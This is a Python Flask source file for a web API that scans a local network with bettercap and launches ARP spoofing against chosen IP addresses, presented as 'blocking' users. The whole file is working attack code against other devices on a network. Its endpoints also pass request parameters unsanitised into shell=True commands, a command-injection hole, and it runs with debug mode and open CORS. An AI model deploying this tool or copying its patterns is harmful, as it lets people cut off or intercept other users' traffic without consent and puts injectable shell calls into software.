from flask import Flask, jsonify, request
from flask_cors import CORS
import psutil
import subprocess
import netifaces
import json
import time
from typing import List, Dict
import threading
import os

app = Flask(__name__)
CORS(app)

# Store active ARP spoofing sessions
active_sessions = {}

def get_network_interfaces() -> List[str]:
    """Get list of available network interfaces"""
    return netifaces.interfaces()

def get_network_users(interface: str) -> List[Dict]:
    """Get list of network users using ARP scanning"""
    try:
        # Use bettercap to scan the network
        cmd = f"bettercap -iface {interface} -eval 'net.probe on; sleep 5; net.show'"
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
        
        if result.returncode != 0:
            return []
            
        # Parse bettercap output
        devices = []
        for line in result.stdout.split('\n'):
            if '192.168.' in line or '10.0.' in line:  # Basic IP detection
                parts = line.split()
                if len(parts) >= 3:
                    ip = parts[0]
                    mac = parts[1]
                    hostname = parts[2] if len(parts) > 2 else 'Unknown'
                    devices.append({
                        'ip': ip,
                        'mac': mac,
                        'hostname': hostname,
                        'status': 'active'
                    })
        return devices
    except Exception as e:
        print(f"Error scanning network: {str(e)}")
        return []

def start_arp_spoofing(interface: str, target_ip: str, gateway_ip: str):
    """Start ARP spoofing for a specific target"""
    try:
        # Start bettercap ARP spoofing
        cmd = f"bettercap -iface {interface} -eval 'set arp.spoof.targets {target_ip}; arp.spoof on'"
        process = subprocess.Popen(cmd, shell=True)
        active_sessions[target_ip] = {
            'process': process,
            'interface': interface,
            'target_ip': target_ip,
            'gateway_ip': gateway_ip,
            'start_time': time.time()
        }
        return True
    except Exception as e:
        print(f"Error starting ARP spoofing: {str(e)}")
        return False

def stop_arp_spoofing(target_ip: str):
    """Stop ARP spoofing for a specific target"""
    if target_ip in active_sessions:
        try:
            session = active_sessions[target_ip]
            session['process'].terminate()
            del active_sessions[target_ip]
            return True
        except Exception as e:
            print(f"Error stopping ARP spoofing: {str(e)}")
    return False

@app.route('/api/network/interfaces', methods=['GET'])
def get_interfaces():
    return jsonify(get_network_interfaces())

@app.route('/api/network/users', methods=['GET'])
def get_users():
    interface = request.args.get('interface', '')
    if not interface:
        return jsonify({'error': 'Interface parameter is required'}), 400
    return jsonify(get_network_users(interface))

@app.route('/api/network/block/<ip>', methods=['POST'])
def block_ip(ip):
    interface = request.args.get('interface', '')
    gateway = request.args.get('gateway', '')
    
    if not interface or not gateway:
        return jsonify({'error': 'Interface and gateway parameters are required'}), 400
        
    if start_arp_spoofing(interface, ip, gateway):
        return jsonify({'status': 'success', 'message': f'Started blocking {ip}'})
    return jsonify({'status': 'error', 'message': 'Failed to start blocking'}), 500

@app.route('/api/network/unblock/<ip>', methods=['POST'])
def unblock_ip(ip):
    if stop_arp_spoofing(ip):
        return jsonify({'status': 'success', 'message': f'Stopped blocking {ip}'})
    return jsonify({'status': 'error', 'message': 'Failed to stop blocking'}), 500

@app.route('/api/network/active-sessions', methods=['GET'])
def get_active_sessions():
    return jsonify({
        'sessions': [
            {
                'target_ip': session['target_ip'],
                'interface': session['interface'],
                'duration': time.time() - session['start_time']
            }
            for session in active_sessions.values()
        ]
    })

if __name__ == '__main__':
    app.run(debug=True, port=5000) 